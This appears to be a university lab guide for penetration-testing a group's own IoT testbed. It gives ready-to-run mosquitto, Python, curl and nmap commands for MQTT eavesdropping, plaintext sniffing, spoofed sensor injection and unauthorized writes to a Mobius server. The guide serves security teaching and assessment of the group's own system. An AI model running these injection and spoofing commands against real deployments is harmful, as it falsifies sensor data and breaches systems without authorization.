# Peer Penetration Testing & Sniffing Guide (Lab 1 Baseline)

This guide provides exact step-by-step commands for team members and peers using separate devices (laptops, phones, or VMs) on the same lab network to sniff, eavesdrop, and inject malicious data into the Group 3 IoT testbed.

---

## 1. Network & Target Specifications

* **Target Host IP (`<HOST_IP>`):** `<TARGET_IP>` *(Check `ipconfig` on the host laptop)*
* **MQTT Broker:** `<TARGET_IP>:1883` (No TLS, Anonymous Enabled)
* **Mobius IN-CSE Platform:** `http://<TARGET_IP>:7579/Mobius`
* **Monitored Topics:**
  * `campus/sensor01/telemetry`
  * `campus/sensor02/telemetry`
  * `campus/+/telemetry`

> **Prerequisite on Host Laptop:**  
> Run `1_SETUP_ENVIRONMENT.bat` once to open ports 1883 and 7579 in Windows Defender Firewall and enable Mosquitto external listener `0.0.0.0`.

---

## 2. Attack 1: Unauthenticated MQTT Eavesdropping

Peers can passively listen to all real-time sensor telemetries published across the network without any login or password.

### Option A: Using Mosquitto CLI Client
Run this in terminal/command prompt:
```bash
mosquitto_sub -h <TARGET_IP> -t "campus/#" -v
```
*(Or listen to absolutely every topic on the broker):*
```bash
mosquitto_sub -h <TARGET_IP> -t "#" -v
```

### Option B: Using Python on Peer Machine
```python
import paho.mqtt.client as mqtt

def on_message(client, userdata, msg):
    print(f"[INTERCEPTED] {msg.topic} -> {msg.payload.decode()}")

c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="peer_eavesdropper")
c.on_message = on_message
c.connect("<TARGET_IP>", 1883)
c.subscribe("campus/#")
c.loop_forever()
```

**Observed Result:** Every 5 seconds, real-time JSON packets from `sensor01` and `sensor02` will print directly on your terminal.

---

## 3. Attack 2: Wireshark Packet Sniffing (Plaintext Telemetry)

1. Open **Wireshark** on the peer laptop.
2. Select your active network interface (e.g., **Wi-Fi** or **Ethernet**).
3. Apply the display filter:
   ```wireshark
   ip.addr == <TARGET_IP> && mqtt
   ```
4. Look for packets with `Msg Type: Publish Message (3)`.
5. Expand `MQ Telemetry Transport Protocol` $\rightarrow$ `Message`.
6. **Vulnerability Confirmed:** The telemetry JSON `{"device":"sensor01","temp":...,"hum":...}` is completely readable in ASCII plaintext with zero TLS encryption (*MTSFB: T-Sec-4 / R-Sec-3*).

---

## 4. Attack 3: Malicious Data Injection (Temperature Spoofing)

Peers can impersonate legitimate sensor nodes and inject rogue sensor values (e.g., 99.9 °C) directly into the system.

### Option A: Using Mosquitto Pub CLI
```bash
mosquitto_pub -h <TARGET_IP> -t "campus/sensor01/telemetry" -m "{\"device\":\"sensor01\",\"temp\":99.9,\"hum\":0,\"status\":\"INJECTED_BY_PEER\"}"
```

### Option B: Using Python Script
```python
import paho.mqtt.client as mqtt
import json, time

fake_reading = {
    "device": "sensor01",
    "temp": 99.9,
    "hum": 0,
    "status": "EXPLOITED_BY_PEER_DEVICE",
    "ts": int(time.time())
}

c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="peer_rogue_injector")
c.connect("<TARGET_IP>", 1883)
c.publish("campus/sensor01/telemetry", json.dumps(fake_reading), qos=1)
c.disconnect()
print("Injected fake 99.9 C reading successfully!")
```

**Observed Result:**  
Watch the host laptop's Bridge terminal window: it immediately picks up your injected payload and forwards it to Mobius with `X-M2M-RSC: 2001`!

---

## 5. Attack 4: Spoofed Originator & Unauthorized Write in Mobius

Mobius IN-CSE has no Access Control Policies (ACP) configured in this baseline. Any peer can claim arbitrary originators like `Chacker` or `CAdmin`.

### Read Telemetry as Rogue Originator:
```bash
curl -i http://<TARGET_IP>:7579/Mobius/sensor01/telemetry/la \
  -H "X-M2M-Origin: Chacker" \
  -H "X-M2M-RI: rq-peer-read" \
  -H "X-M2M-RVI: 3" \
  -H "Accept: application/json"
```

### Inject ContentInstance (ty=4) Directly into Mobius Database:
```bash
curl -i -X POST http://<TARGET_IP>:7579/Mobius/sensor01/telemetry \
  -H "X-M2M-Origin: Chacker" \
  -H "X-M2M-RI: rq-peer-write" \
  -H "X-M2M-RVI: 3" \
  -H "Content-Type: application/json;ty=4" \
  -H "Accept: application/json" \
  -d "{\"m2m:cin\":{\"con\":{\"attacker\":\"peer_laptop\",\"action\":\"UNAUTHORIZED_INJECTION\"}}}"
```

**Observed Result:**  
Mobius returns `HTTP/1.1 201 Created` with header `X-M2M-RSC: 2001`, proving complete lack of authorization controls (*MTSFB: T-Sec-2 / R-Sec-2*).

---

## 6. Attack 5: Network Service Reconnaissance (Nmap)

Run an Nmap scan from the peer laptop to discover exposed services on the testbed:
```bash
nmap -sV -p 1883,3306,7579 <TARGET_IP>
```

**Expected Scan Output:**
```text
PORT     STATE SERVICE VERSION
1883/tcp open  mqtt    Mosquitto
3306/tcp open  mysql   MySQL 8.4
7579/tcp open  http    Node.js Express / Mobius IN-CSE
```
All three backend infrastructure services are exposed directly on the local network without firewall segmentation or port filtering (*MTSFB: T-Sec-5 / R-Sec-6*).
